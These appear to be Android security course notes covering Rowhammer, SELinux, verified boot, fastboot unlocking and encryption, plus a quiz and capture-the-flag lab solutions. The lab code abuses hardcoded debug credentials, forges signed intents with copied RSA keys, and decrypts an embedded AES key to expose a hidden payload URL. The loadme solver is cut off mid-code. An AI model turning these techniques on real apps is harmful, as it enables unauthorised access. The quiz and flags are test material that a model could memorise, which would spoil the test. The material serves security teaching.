- Example 1: Google's Project Zero has identified critical security flaws in Samsung's Exynos modems that expose them to "Internet-to-baseband remote code execution" attacks with no user interaction required
- Example 2: Shannon, a pwn2own baseband exploit (here and here)
- The vulnerabilities allow an attacker to remotely compromise a phone at the baseband level, and in some cases, only the victim's phone number is needed to exploit the bugs

Bootloader vulnerabilities (regarding the baseband processor, so handling of voice calls, text messages, data connections, radio interface/cellular networks interaction) can pose significant security risks, potentially leading to the execution of arbitrary code as part of the bootloader.

- These vulnerabilities have been identified in various bootloaders across a wide range of devices, including computers, embedded systems, and Android devices – this can happen, considering at its core, bootloader is a program
- For instance, a considerable number of computers made in the past decade have been found to be affected by Secure Boot bypass vulnerabilities, allowing attackers to execute arbitrary code before the operating system loads

Consider the last scenario, the *attack surface on hardware (RAM)*. A famous example is the Rowhammer bug, which is a security exploit that takes advantage of an unintended side effect in dynamic randomaccess memory (DRAM).

- It occurs when memory cells interact electrically by leaking their charges, potentially leading to changes in the contents of nearby memory rows that were not addressed in the original memory access
- The net effect of the Rowhammer bug is that it can cause bit flips in adjacent rows of memory, leading to potential security vulnerabilities, for example over process page tables and gain read-write access

Here, there is the memory before (left) and after (right) after stimulation achieving this bug:

![Image on page 116, not described yet](images/03f4e0b631f8.webp)

![Image on page 116, not described yet](images/c6929fc8dde3.webp)

Here how the Rowhammer exploitation works:

- the attacker actively tries to cause bit flips
- in specific parts of the memory so to obtain an advantage
- which usually consists in getting root privileges

The usual trick is this: push the OS to allocate a page table entry in a vulnerable location:

- Page table entries contain "virtual address ⇒ physical address" maps
- If an attacker can tweak one, he can point a given virtual address (VA) to what he wants

Rowhammer bugs have been exploited in many contexts and with many goals and here are some examples:

- Escaping Native Client sandbox – secure to run untrusted native machine code in browser - Escaping javascript browser sandbox – isolating web scripts avoiding arbitrary code execution - Cross-VM exploitation – compromise of VM isolation
- Drammer, rowhammer for ARM mobile platforms
- gain unauthorized access to sensitive data using dynamic access leak methods

In the end, not all bugs are as easy to fix.

- *Traditional* memory corruption bugs are "easy" to fix
- Very well-oiled pipeline to go from report to fix
- *Design* bugs are much more *difficult* to fix
- Design bug: the design itself is broken, not just a small implementation detail
- There is no standardized process: it's more difficult to report and get fixed
- The fix may cause a significant code rewrite (and devs don't like it)
- This may introduce overhead / backward compatibility problems / new bugs 1) Select which attack does not involve social engineering among the following ones:

a. Impersonation: Pretending to be someone else, such as a coworker or a representative from a reputable organization, to gain trust and manipulate individuals into providing confidential information b. Phishing: sending fraudulent emails or messages that appear to be from a trustworthy source to deceive individuals into revealing sensitive information or performing certain actions c. Data Masking: a technique used to protect sensitive information by replacing it with fictional or obfuscated data

2) How can you attack an app by exploiting dynamic code loading technique?

a. By sniffing the network traffic during the download of the binary file from a remote server b. By replacing the original downloaded binary file with a malicious one c. By inspecting the code to be dynamically loaded in the private directory of the app

3) Which is NOT a likely reason that leads towards cryptographic vulnerabilities?

a. Network traffic in cleartext b. Misuse of cryptographic libraries c. Poor implementation of cryptographic libraries

4) What is the Android Confused Deputy attack, and how does it work? Select the correct answer a. The Confused Deputy attack is a security vulnerability that occurs when an Android app grants excessive permissions to other apps without appropriate authorization checks. It allows a malicious app to misuse the granted permissions and access sensitive user data or perform unauthorized actions b. The Confused Deputy attack is a social engineering technique where an attacker tricks an Android user into downloading and installing a malicious app that steals sensitive information. The attack typically involves phishing emails or fake app stores c. The Confused Deputy attack is a method of exploiting vulnerabilities in the Android operating system to gain unauthorized root access to a device. It works by bypassing the security mechanisms and gaining escalated privileges

5) What is Android overpermissioning, and what are its implications?

a. Android overpermissioning is a technique used by malicious apps to gain unauthorized access to user data by exploiting vulnerabilities in the Android operating system b. Android overpermissioning is the phenomenon where Android apps request more permissions than necessary for their intended functionality. This can potentially expose user data to privacy risks and increase the attack surface for potential security breaches c. Android overpermissioning refers to the practice of granting unnecessary permissions to Android apps, leading to reduced performance and increased battery consumption

6) What is zip path traversal, and how does it pose a security risk?

a. Zip path traversal is a technique used to compress and extract files and folders in a compressed ZIP archive. It does not pose any security risk but is solely a method for managing files b. Zip path traversal is a security vulnerability that allows an attacker to extract files to arbitrary locations on a system, potentially overwriting sensitive files or executing malicious code c. Zip path traversal is a feature in ZIP compression that allows users to navigate through the directory structure of a compressed archive. While it may confuse users, it does not pose any security risk

#### 14.2 CHALLENGE 12 – FRONTDOOR

Challenge description:

*This task may seem like an easy, silly, and unrealistic toy sample, but many real-world apps screwed up the* *same way. Find the vulnerability exposed by the frontdoor app and exploit it in your own app!*

Solution

Let’s start from the usual:

```
jadx -d out frontdoor.apk
```

In the output folder, in the usual “com/mobiotsec/app” folder, we see four files; the most interesting ones are the MainActivity itself and the Flag.java files.

Starting from the first one, we see what the code does is basically having a server URL which gets called by the connection opening with a GET method and then the connection tries to retrieve data in a readable format, both UTF-8 and in an encoded form. So, basically:

- we see that it sends a get request to root at http://10.0.2.2:8085
- if not in debug mode, it sends the request with the strings inserted by user
- otherwise we see a prefilled pair user/pwd like

```
`username=testuser&password=passtestuser123`
```

- Infact, inside the frontdoor folder there is a *server* folder, with a Dockerfile ready to call and execute.

We get told we are expected to find and exploit the vulnerability inside our app, so we should create a MaliciousApp in Android Studio to do just that. Basically, we should be able to write some code which exploits the server call and call it a day retrieving the flag.

Given we are calling a server, we should add inside the Manifest file the Internet permission, specifically:

```
•  <uses-permission android:name="android.permission.INTERNET"/>
```

Also, consider the code execution may give problems, given the network is HTTP and not secure. So, inside res/xml folder, it needs to be create a “network\_security\_config.xml” in which you specify the traffic is not protected:

\<?xml version="1.0" encoding="utf-8"?\> \<network-security-config\> \<base-config cleartextTrafficPermitted="true"\>

![Image on page 119, not described yet](images/1c153ebcb2f0.webp)

The complete manifest, then, consider a class setting as the main entry point our class we will comment next: \<?xml version="1.0" encoding="utf-8"?\> \<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="com.example.frontdoor"\> \<application android:networkSecurityConfig="@xml/network\_security\_config" android:allowBackup="true" android:icon="@mipmap/ic\_launcher" android:label="@string/app\_name" android:roundIcon="@mipmap/ic\_launcher\_round" android:supportsRtl="true"\> \<activity android:name="com.example.frontdoor.FlagCaller" android:exported="true"\> \<intent-filter\> \<action android:name="android.intent.action.MAIN" /\> \<category android:name="android.intent.category.LAUNCHER" /\> \</intent-filter\> \</activity\> \</application\> \<uses-permission android:name="android.permission.INTERNET" /\> \</manifest\>

Consider also we’re trying to exploit an application sending a username and a password maliciously via a function which connects to the desired URL via a GET method, then the response is read via buffered read and then the string is built over time. The flag will be printed inside the logs when executed. We just need a class extending the activity, hence getting the parameters via a GET call.

Remember to first run the server via: sudo ./docker\_build.sh – sudo ./docker-run.sh If you are doing the right call, but wrong parameters, this prompt gets called inside Logcat of Android

Studio:

```
2023-12-12 22:02:17.896 10327-10348 MOBIOTSEC
com.example.frontdoor                I  <html>
     <head>
           <title>Home</title>
           <meta charset='utf-8'/>
     </head>
     <body>
Wrong parameters!  </body>
</html>
2023-12-12 22:02:44.227 10327-10338 System
com.example.frontdoor - A resource failed to call close.
```

So, we use as a code a ThreadPoolExecutor to run the network call on a background thread. Then we use a ThreadPoolExecutor will automatically create and manage a pool of threads for handling asynchronous tasks. The Future object is used to get the result of the network call once it has completed.

Basically, we open a connection via GET with the parameters specified inside the getFlag function and then via usual InputStream and BufferedReader parsing, we open the stream and disconnect when we are done.

package com.example.frontdoor; import android.app.Activity; import android.os.Bundle; import android.util.Log; import androidx.annotation.Nullable; import java.io.BufferedReader; import java.io.InputStream; import java.io.InputStreamReader; import java.net.HttpURLConnection; import java.net.URL; import java.nio.charset.StandardCharsets; import java.util.concurrent.ExecutorService; import java.util.concurrent.Executors; import java.util.concurrent.Future;

```
public class FlagCaller extends Activity {
    private static final String TAG = "MOBIOTSEC";
```

@Override

```
    protected void onCreate(@Nullable Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        ExecutorService executorService = Executors.newSingleThreadExecutor();
        Future<String> future = (Future<String>) executorService.submit(new WebService());
        try {
            String response = future.get();
            Log.i(TAG, response);
        } catch (Exception e) {
            Log.e(TAG, Log.getStackTraceString(e));
        } finally {
            executorService.shutdown();
        }
    }
    private class WebService implements Runnable {
```

@Override

```
        public void run() {
            try {
```

URL mUrl = new URL("http://10.0.2.2:8085");

```
                String urlParameters = "username=testuser&password=passtestuser123";
                byte[] postData = urlParameters.getBytes(StandardCharsets.UTF_8);
```

HttpURLConnection conn = (HttpURLConnection) new URL(mUrl + "?" + urlParameters).openConnection(); conn.setRequestMethod("GET"); conn.setRequestProperty("Content-Length", Integer.*toString*(postData.length)); conn.setDoOutput(true); conn.getOutputStream().write(postData);

InputStream inputStream = conn.getInputStream();

```
                BufferedReader reader = new BufferedReader(new InputStreamReader(inputStream));
                String line;
                StringBuilder response = new StringBuilder();
                while ((line = reader.readLine()) != null) {
                    response.append(line);
                }
                reader.close();
                inputStream.close();
                conn.disconnect();
                Log.i(TAG, response.toString());
            } catch (Exception e) {
                Log.e(TAG, Log.getStackTraceString(e));
            }
        }
    }
}
```

If everything goes well, inside Logcat we find:

```
2023-12-12 22:21:58.476 10747-10769 MOBIOTSEC
com.example.frontdoor                I  <html> <head>
     <title>Home</title>  <meta charset='utf-8'/>  </head>
     <body>  Here's your reward: FLAG{forma_bonum_fragile_est}
     </body></html>
```

#### 14.3 CHALLENGE 13 – NOJUMPSTARTS

The challenge as uploaded on Moodle had no text to note here; we jump directly to the solution.

Solution

We are given an apk file a Python script. We decompile the apk with jadx via command

```
jadx -d out victim.apk
```

In the usual output folder, this time around, apart from the Main Activity, there are four classes: A/B/C and the Main file. Let’s analyze each one of these.

Inside Main file, there are the private and the public key of RSA, which gets encoded in two different public cryptography schemas. Basically, it seems we are signing the message and building the intent via message this way, signing with author and message itself.

Basically, the A/B/C classes get called in order via the creation of an Intent and its extra, creating the flag and then signing both the message and the author; if everything is done correctly, the authentication is done well, considering the activity result each time.

Infact, first there is the buildIntent from A to B, then from B to C and if we go into C, we reply with the correct flag from the MainActivity.

At the end of the day, also looking inside the MainActivity, it seems like we are calling the Intent setting the flag this way, then expecting a possible result, hence getting a possibly right flag. So, the logic would be to call these methods in order and then get the flag inside our malicious app implementation. What we have to do would be use the signing logic to get at least to C.

Here is a possible code outline for getting the flag:

1. Create a new app with the same package name as the legitimate app.

2. Generate the private and public keys for each activity in the chain.

3. Use the correct keys to sign the messages from each activity.

4. Pass the signed messages to the next activity in the chain.

5. Repeat steps 3 and 4 until you reach the C activity.

6. The C activity will return the flag.

So, let’s start from building the chain; we would need to copy the entire code of Main in order to get to the solution, otherwise, we wouldn’t be able of recostructing the flag properly.

Basically, a right code would follow this implementation: package com.example.nojumpstarts; import android.app.Activity; import android.content.ComponentName; import android.content.Intent; import android.os.Bundle; import android.util.Log; import java.util.Objects;

```
public class MainActivity extends Activity {
    private static final String TAG = "MOBIOTSEC";
```

@Override

```
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        Log.i(TAG, "Created the activity");
    }
```

@Override

```
    protected void onStart() {
        super.onStart();
        String msg = "Main-to-A/A-to-B/B-to-C";
        // Use the buildIntent method from Main to create the intent
        Intent data = null;
        try {
            data = Main.buildIntent("Main", "C", null);
        } catch (Exception e) {
            throw new RuntimeException(e);
        }
        Log.i(TAG, "Signed the message and created intent");
        if (Objects.requireNonNull(data).resolveActivity(getPackageManager()) != null) {
            // We then set authmsg and authsign as extras
            data.putExtra("authmsg", msg);
            // We can then sign the message with the code already present inside "Main"
            // The following has to be try-catch surrounded
            try {
                data.putExtra("authsign", Main.sign(msg));
            } catch (Exception e) {
                Log.e(TAG, Log.getStackTraceString(e));
            }
            Log.i(TAG, "Sent intent successfully");
            startActivityForResult(data, 1);
        }
    }
```

@Override

```
    protected void onActivityResult(int requestCode, int resultCode, Intent data){
        super.onActivityResult(requestCode, resultCode, data);
        if (data != null) {
            String flagValue = data.getStringExtra("flag");
            if (flagValue != null) {
                Log.i(TAG, flagValue);
            } else {
                Log.e(TAG, "Flag not present in the intent");
            }
        } else {
            Log.e(TAG, "Received null intent");
        }
    }
}
```

Infact, when launching the command via the Python script checker, the flag gets printed:

```
> python3 nojumpstarts_checker.py victim.apk app-debug.apk
…….
12-13 09:29:29.923 13801 13801 I MOBIOTSEC: Created the activity
12-13 09:29:29.936 13801 13801 I MOBIOTSEC: Signed the message and
created intent
12-13 09:29:29.939 13801 13801 I MOBIOTSEC: Sent intent successfully
12-13 09:29:30.071 13801 13801 I MOBIOTSEC: FLAG{virtus_unita_fortior}
```

#### 14.4 CHALLENGE 14 – LOADME

The challenge as uploaded on Moodle had no text to note here; we jump directly to the solution.

Solution

We are given only the apk file this time around. We decompile the apk with *jadx* via command

```
jadx -d out loadme.apk.
```

In the usual output folders, there is more stuff to check, composed of two folders: check and loadme. Let’s inspect those one by one.

Starting from the check folder, the only interesting thing appears from the Check.java file itself, which checks for a string parameter when called and if called correctly returns the flag, which appears in plain text.

Inside the loadme folder, there is a DoStuff class which is the usual “random mess” kind of class. Specifically, we can see there is some Base64 involved, also it sets the *strict mode*.

A strict mode is a developer tool that helps to identify usage of disk and network operation on the main thread, on which app is interacting with a user. It will help to prevent accidental usage of disk and network tasks on the main thread.

Apart from a vector initialized and other functions which put Base64 strings at random, there is a df function, which takes a URL, opens a connection and if connection was opened OK (HTTP 200 code), checks if header is in the right format, taking a file in input and then seeting the save file path. Seems like this function only checks for a file of some sort, not interesting.

The lc function loads from the absolute path a .dex file, which probably is the file called from the previous function and then via reflecion calls their own methods when loaded correctly. The start function instead gets the absolute path and context and then sets the strict mode for the treads called.

We can understand the .dex file gets downloaded via the right URL and then this way we correctly retrieve the flag.

The “good stuff” happens inside the ds function, which gets a cyphertext in Base64, decodes it, considers the vector and splits the key in parts as an AES encoding or similar ones and returns the string decoded. In order to solve it, we craft our solution also using *ds* as a function:

Specifically, the first thing coming to our eyes is, from the *start* method, this one:

String path = df(gu(), ctx.getCodeCacheDir().getAbsolutePath());

The gu() function invokes another utility function with an encrypted string as its parameter. This is the string we want to reverse.

Also, this line:

SecretKeySpec skeySpec = new SecretKeySpec((parts\[1\] + parts\[0\] + "key!").getBytes("UTF-8"), "AES"); Specifies we are combining “mobiotsec” and “com” with “key!”, resulting in:

SecretKeySpec skeySpec = new SecretKeySpec("mobiotseccomkey!".getBytes("UTF-8"), "AES"); We can substitute that inside our code in ds function. Basically, the ds function returns a decrypted URL in combo with the gu() one, downloadcing a .dex file which invokes the methods, returning a temporary file.

The file gets downloaded from the path: https://www.math.unipd.it/~elosiouk/test.dex

Starting from the downloaded file, let’s decrypt it, even with *jadx* and let’s see what we get. Here, there is in particular the LoadImage class which is particularly interesting, which basically sets the decrypt string explictly and other methods which, when decrypted, allow to understand where the class is generated from, from which method, assets and codename.

Here we see the load and loadclass, which look both for files and try to find them, invoking their method when considering their absolute path.

When executing those methods, one can see that the Check class, which contains the folder in clear is called, then loading an asset as a .png file. Let’s look inside the assets folder then, which in reality is not even a .png, but actually a .dex file. Let’s inspect this one with *jadx* too.

Infact, looking inside the file, we see a simple boolean check which conducts us towards the flag correctly,

```
so: FLAG{memores_acti_prudentes_futuri}
```

A possible solver can be: import java.io.File; import java.io.FileOutputStream; import java.io.IOException; import java.io.InputStream; import java.net.HttpURLConnection; import java.net.URL; import java.util.Base64; import java.util.regex.Pattern; import javax.crypto.Cipher; import javax.crypto.spec.IvParameterSpec; import javax.crypto.spec.SecretKeySpec;

```
class Solver {
// The IV is the same for all the links
private static byte[] initVector = {-34, -83, -66, -17, -34, -83, -66, -17, -34, -83, -66, -17, -34, -83, -66, -17};
// Method which downloads the file from the URL and saves it to the disk from encrypted link
// gu stands for get url
private String gu() {
return ds("Bj9yLW24l0OpvkoxoPXLb+UqJGp1t1slVcl/aTlHM+iolk4i083NV8E1LNJj/6w1");
}
// ds stands for decrypt string
private String ds(String enc) {
try {
```

byte\[\] ciphertext = Base64.getDecoder().decode(enc.getBytes()); // Decoding the link

```
IvParameterSpec iv = new IvParameterSpec(initVector);
// Combining this from the package name and the class name
SecretKeySpec skeySpec = new SecretKeySpec("mobiotseccomkey!".getBytes("UTF-8"), "AES");
Cipher cipher = Cipher.getInstance("AES/CBC/PKCS5PADDING");
cipher.init(2, skeySpec, iv);
String decoded = new String(cipher.doFinal(ciphertext));
return decoded;
} catch (Exception e) {
e.printStackTrace();
return null;
}
}
//These functions are used to decrypt the strings
// its names are acronyms - gc/generate class name, gm/generate method name, ga/generate argument,
```

gcn/generate code name

```
private static String gc() {
return decrypt_ds("zbTHGeQeUUxj3dJ43fDwkcKmk4erD60GZXReeWl3ITA=");
}
private static String gm() {
return decrypt_ds("LlzQOUB3opWgJZeFNI/Jsg==");
}
private static String ga() {
return decrypt_ds("oxTrCOohrr2fAZfJZAjcNA==");
}
private static String gcn() {
return decrypt_ds("FxojiPxNKXdtYiY65LK1CA==");
}
private static String decrypt_ds(String s) {
try {
SecretKeySpec skeySpec = new SecretKeySpec("mobiotseccomkey!".getBytes("UTF-8"), "AES");
IvParameterSpec iv = new IvParameterSpec(initVector);
Cipher cipher = Cipher.getInstance("AES/CBC/PKCS5PADDING");
cipher.init(2, skeySpec, iv);
```

String decoded = new String(cipher.doFinal(Base64.getDecoder().decode(s.getBytes()))); return decoded;

```
} catch (Exception e) {
e.printStackTrace();
return null;
}
}
public static void main(String[] args) {
// The decrypted link is: https://www.math.unipd.it/~elosiouk/test.dex
String gu = new Solver().gu();
System.out.println("Class loaded successfully from: " + gu);
System.out.println(gc());
System.out.println(gm());
System.out.println(ga());
```

### 15 GOOGLE SECURITY SERVICES, ANDROID SELINUX, ANDROID HARDWARE

### SECURITY (LECTURE 11)

So far, we talked about the different layers of the Android Framework Applications (left figure) and the sandbox model that prevents communication between applications unless they have IPC – InterProcess Communication. Each app has its own UID. Apart from the sandbox separation, there is also *the user* *space/kernel space* *separation* (right figure), as an additional mechanism to prevent damages to the system.

![Image on page 128, not described yet](images/2561d83f5475.webp)

![Image on page 128, not described yet](images/b8fdb38df3e1.webp)

Google introduced overtime many mechanisms to prevent such problems; let’s tackle the main ones:

- Google Security Services
- Such as Google Play Store and different others, designed to enhance the security of the Android ecosystem
- Android OS / Linux kernel
- Device hardware
- Specific hardware components

Let’s analyze each one more in detail then, starting from the Google Security Services.

- *Google Play*
- A main place from where to install apps
- Some static/dynamic analysis tools were installed inside the Play Store to prevent such attacks; still, they are not enough because the attackers always manage ways to bypass those
- Developers and "apps on your phone" are linked via app signatures
- We can use signatures to check if there are malicious duplicates of legitimate apps on the store
- Community reviews, app security scanning, etc.
- Also check this info: reviews, info on the developer, etc.
- *Android Updates*
- Updates via the web or Over The Air (OTA updates)
- *Monthly Security Updates*
- A new security update every month (available via OTA – details here)
- It pushes users to buy new devices to “stay afloat” with Android versions

The very first entry point of a malware is the Google Play Store, so if something strange happens, the first thing to do would be sending a *bug report*, and that details issues, glitches, or unexpected behavior encountered in software or a system.

- It typically includes information such as the steps to reproduce the issue, the expected vs. actual outcomes, the environment in which the bug occurred, and any relevant screenshots or error messages.
- The process of evaluating and prioritizing bug reports or issues based on their severity, impact, and urgency is called *triaging*

It’s important to identify the *process type*, for many aspects actually considered in previous lecture, so:

- Constrained process, Unprivileged process, Privileged process, Trusted Computing Base (TCB), Bootloader, Trusted Execution Environment (TEE)

It is also useful to understand:

- whether the bug or issue manifests *locally or remotely* on the device/system or can be triggered remotely, possibly through a network or external means
- there’s the need to analyze the *severity* level: Critical, High, Moderate, Low.

Project Treble is a significant initiative by Google to address one of Android's core challenges: *fragmentation* and the *slow update cycle* for many devices.

- Fragmentation refers to the wide variety of devices running different versions of the Android operating system. This makes it challenging for devs to create apps working on all devices - Many Android devices, especially those from non-Google manufacturers, face delays in receiving updates to the latest Android versions and this slow update cycle is problematic
- Google signals to the manufacturers the bug and its responsibility of the mobile vendor to introduce the patches over their system, reworking their parts hence introducing delay

Before Project Treble, there was no clear interface between the core Android OS framework and the vendor implementation and when Google released updates to the Android OS, device vendors had to rework their specific implementations to ensure compatibility.

The following figures summarize working up to Android 7.x with no Treble (left) and Android 8.0+ with Project Treble (right), which introduced separation between the official Android OS code and the vendor code:

![Image on page 129, not described yet](images/dad5af549224.webp)

![Image on page 129, not described yet](images/916bf2093709.webp)

Let’s list the various Google Security Services:

- Backup service, which allows apps to implement data backup mechanisms (doc here)
- This ensures that user data can be securely stored in the cloud, allowing for seamless data restoration in case of device changes or data loss
- Firebase Cloud Messaging (FCM), which is a cloud-based service that facilitates the delivery of "push" notifications from the cloud to Android devices (doc here)
- App developers can use FCM to send real-time updates, notifications, or messages to users' devices, enhancing user engagement and providing timely information
- SafetyNet, which is a framework to check the integrity of the device (*both hardware and* *software* components)
- It is a privacy preserving intrusion detection system to assist Google tracking and mitigating known security threats and sends updates to Google
- It runs on all Google phones – now being replaced by Play Integrity API
- SafetyNet Attestation is highlighted as an API used to determine whether a device is "CTS compatible” (which refers to Android Compatibility Tests, assessments to ensure that a device meets the compatibility standards set by Android)
- It collects a software + hardware profile in a trusted way, checking if the app has been modified by an unknown source
- It is defined as “anti-abuse”, so it allows devs to assess the Android device their app is running on, determining whether services are running genuine apps on genuine devices - Verify Apps, which is a system run by Google that continuously scans apps on the device
- Its full name, because I like you to understand and learn stuff, is *SafetyNet Verify Apps API* and works going into *Settings \> Google \> Security*. Under Verify apps, turn on Scan device

```
for security threats (more here)
```

- Actually, it continuously checks the cached result of an app's analysis
- The search is synchronized with Google, and this allows to notify users which install the same app via Play Store, helping to remove the malware from the Play Store - Android Device Manager, which is a Web app + Android app to locate lost / stolen devices

We discuss now about Kernel Security & SELinux, which remember is a *user-based* permission model, working via *process isolation* and giving an extensible mechanism for secure IPC. It has also the ability to remove unnecessary components. Linux has some set of guarantees:

- Prevents user A from reading user B's files
- Ensures that user A does not exhaust user B's memory
- Ensures that user A does not exhaust user B's CPU resources
- Ensures that user A does not exhaust user B's devices (e.g., telephony, GPS, Bluetooth)

The previous ones hold for Linux, but not for Android, given the user depends on the single application for the latter, not to an environment like in Linux. Infact, in Android, there is the context of the Application Sandbox, where:

- each app is isolated from each other because it’s assigned to a different user
- the sandbox is in the kernel and native code can't bypass it
- to bypass it, an attacker would need to compromise Linux

Google chose to go for the Defense in Depth approach:

- Already discussed before, but this allows multiple layers of security controls placed throughout a system
- It prevents single vulnerabilities from leading to compromise of the OS or other apps - It relies on the principle of redundancy, where each layer of security provides an additional barrier, enhancing overall system resilience against several types of cyber threats

Before introducing the component which was introduced inside the Android Linux Kernel to enhance security, we talk about:

- *DAC: Discretionary Access Control* – access controlled by the resource users
- Each resource has a list of users who can access it
- The data owner sets permission
- Example: Linux file permission
- *MAC: Mandatory Access Control* – access controlled by the system
- There are a number of levels, each user has a specific level (each is immutable)
- A user can access all resources with non-greater level than hers
- Example: SELinux policies

So, let’s talk about SELinux (Security-Enhanced Linux): a Linux kernel security module where rules are immutable and useful to *define access control security policies*.

- It follows a "deny by default" approach
- Unless explicitly allowed, all actions are denied. This principle helps in minimizing the potential attack surface by restricting actions to only those explicitly permitted - There are two modes:
- *Permissive Mode*
- In permissive mode, SELinux logs permission denials but does *not actively enforce* them. This mode is useful for monitoring and debugging, allowing administrators to identify potential issues without disrupting normal operations.
- *Enforcing Mode*
- In enforcing mode, SELinux both logs and actively *enforces permission denials*. This mode is the more secure setting, actively preventing actions that violate the defined security policies.

In SELinux, a "SELinux domain" refers to a label that identifies a process or a group of processes.

- All processes labeled with the same domain are treated as equals in terms of security policies
- This means that processes within the same SELinux domain share similar access rights and permissions
- In the context of Android, early versions of SELinux in Android were associated with specific domains such as installd, netd, vold, and zygote
- These domains were crucial components of the Android operating system, each responsible for specific functions like installation, networking, volume management, and handling application processes
- Current version supports 60+ domains

Consider all of these different Android versions and SELinux in them:

1) In Android 5.0, SELinux introduced *MAC separation*, which means that the system *enforces access control* *policies mandatorily*. This separation enhances security by strictly defining and controlling the permissions and actions that system processes, services, and apps can perform.

- Android 5.0 marked the transition to running SELinux in "enforcing" mode by default, actively enforcing access control policies and denying actions that violate these policies - SELinux contributes to redundancy, because it adds an additional layer by controlling access at the kernel level, complementing other security measures

2) In Android 6.0, SELinux makes the policy more restrictive / tighter domains.

- It introduced *IOCTL (Input/Output Control) filtering*, which refers to the process of selectively allowing or blocking certain commands, hence minimizing exposed services
- The access to the /proc filesystem was extremely limited. The /proc filesystem provides a view into the kernel's internal data structures, and restricting access helps prevent unauthorized information disclosure or manipulation.
- A SELinux sandbox was implemented to isolate processes across per-physical-user boundaries.
- The App's home dir default permissions changed from 751 to 700.

3) In Android 7.0, it broke up the monolithic mediaserver stack into smaller processes, one for each kind of media, as shown here:

![Image on page 132, not described yet](images/71d18a81ba0d.webp)

4) In Android 8.0, it allowed all apps to run with a seccomp-bpf filter, which limits syscalls that apps can use (attack surface reduction)

5) In Android 9.0, each app has an individual SELinux context, and it prevents apps from making their data world-writable.

As shown by this brief discussion and overview, SELinux policies (and Android itself) are in constant evolution and things that work now may not work in the future.

Now, let’s talk about Boot and Verified Boot. The system boots in "stages": everything starts from the ROM and each step (stage) loads and verifies the next one. The figure summarizes everything:

![Image on page 133, not described yet](images/e7b7d25c7366.webp)

Verified Boot strives to ensure all executed code comes from a trusted source (usually device OEMs), rather than from an attacker or corruption.

- It establishes a full chain of trust, starting from a hardware-protected root of trust to the bootloader, to the boot partition and other verified partitions including system, vendor, and optionally OEM partitions.
- During device boot up, each stage verifies the integrity and authenticity of the next stage before handing over execution. In addition to ensuring that devices are running a safe version of Android, Verified Boot check for the correct version of Android with rollback protection.
- Rollback protection helps to prevent a possible exploit from becoming persistent by ensuring devices only update to newer versions of Android. In addition to verifying the OS, Verified Boot also allows Android devices to communicate their state of integrity to the user.

Let’s give an overview of the boot process:

- Unlock the bootloader
- The bootloader (also called *aboot* as the bootloader specific to Android devices) is a small program that initiates the boot process. When the bootloader is unlocked, it allows the installation of custom firmware or modifications to the device's software
- However, unlocking the bootloader breaks the chain of trust, as subsequent stages won't be enforced to ensure the integrity of the system
- The *aboot* itself cannot be changed
- It is activated by the Secondary Boot Loader (SBL) and contains device-specific code and drivers to initialize hardware components and prepare the system for next stage
- This is responsible for loading the next stage of the boot process. If the bootloader is unlocked, it won't enforce the chain of trust over subsequent stages. This flexibility allows users to install custom modifications but comes with security risks
- This holds also for the other partitions
- When the bootloader is unlocked, users can install custom modifications, such as custom ROMs or recovery images. However, it's crucial to note that making unauthorized changes can pose an elevated risk of bricking the device (rendering it unusable)
- Not all devices allow bootloaders to be unlocked
- Some manufacturers lock the bootloader to maintain the integrity and security of the device's software. In a locked bootloader scenario, unauthorized modifications to critical partitions like boot and system are typically not allowed *fastboot* is a tool / protocol for writing data directly on the device's memory; this is implemented in the bootloader (aboot) itself. It's commonly used during the process of unlocking the bootloader, flashing custom recoveries, and installing custom ROMs.

The following are the commands to check if devices are connected and to flash the image contents into the system partition:

```
-  fastboot devices
-  fastboot flash system system.img
```

The following is an example to unlock the bootloader of a Google Pixel 3:

- Boot device in "bootloader mode" (or "fastboot" mode)
- Technique (1)
- press power + volume down button while booting
- a special menu will appear
- Technique (2)

```
▪  $ adb reboot bootloader
```

- This tells the device 'go in bootloader mode'

```
•  $ fastboot flashing unlock
```

- Check the device's screen: confirm to unlock

Device's data is wiped upon bootloader unlock. If unlocked, the bootloader shows a warning to the user every time the device boots.

- By default, you cannot unlock the bootloader
- "Allow OEM unlocking" settings are present
- It's in the "developer options" 'hidden' menu
- *Settings* → *System* → *About phone* → Tap on "*Build number*" 7 times
- Developer options → “*Allow OEM unlocking*” (this may ask for PIN)
- Developer options → “*Allow USB debugging*”
- If a thief steals my phone, he can't do anything with it

The "device state" indicates how freely software can be flashed to a device and whether verification is enforced, and the possible ones are LOCKED (which boot only if the OS is properly signed by the root of trust) and UNLOCKED devices.

You can flash each partitions with new data (with previous command, so fastboot flash system.img) but Factory images from Google come with a flash-all.sh script, like you see here and from following figures:

![Image on page 134, not described yet](images/63a753ead0f0.webp)

![Image on page 134, not described yet](images/04323e053ae6.webp)

There are many partitions to note:

```
-  boot
```

- It contains a kernel image
- ramdisk: small partition, /init & config files, mount other partitions

```
-  system
```

- It contains everything that is mounted at /system
- Android framework, system apps
- vendor: Binary that is not part of AOSP
- userdata: It contains everything that is mounted at /data, third-party apps - radio: the 'radio' image, super sensitive, run on its own processor
- recovery: like boot, but for 'recovery mode'

There are two modes of booting your device (to choose one of booting modes go in bootloader mode and then choose "start" vs. "recovery mode"):

- "Normal mode"
- The system you are used to know, Android OS, etc.
- boot partition → system → vendor / userdata
- Recovery mode
- By default, empty
- Extremely basic system to perform "admin" operations
- Once the bootloader is unlocked, you can flash what you want here

An extremely popular custom recovery image for Android-based device is TWRP, often employed in modding, available here and just flash with \$ fastboot flash recovery \<twrp.img\> The "system" partition contains Android's kernel, OS libraries, application runtime, "the framework", and pre-installed apps and for this reason it is readonly, and it helps preventing attacker's persistence on the device, given it is protected.

You can boot the device in "safe mode", usually activated this way: press device's power button + volume down button when the animation starts. In safe mode, third-party apps are not started automatically, but they can be launched "manually" by the owner. This prevents user-space attacker's persistence.

Then, let’s talk about Data Encryption, with doc here. User-created data are encrypted before writing to disk and from Android 5.0+ there is *full-disk encryption*:

- One single key protected by the user's device password
- The user must provide her credentials upon boot
- UX problems: nothing works without password, not even alarm clocks

Another thing to note, introduced since Android 7.0+ is *file-based encryption (FBE)*:

- Files are encrypted with different keys, which can be unlocked independently
- Apps can work in a limited context before full unlock
- It makes work profiles more secure: not only one "boot-time password"
- It encrypts file contents and names and does not encrypt other information (such as directory layout, file sizes, permissions, timestamps).
- Android 9 has support for metadata encryption, given it encrypts whatever is not encrypted by FSE and it needs hardware support.

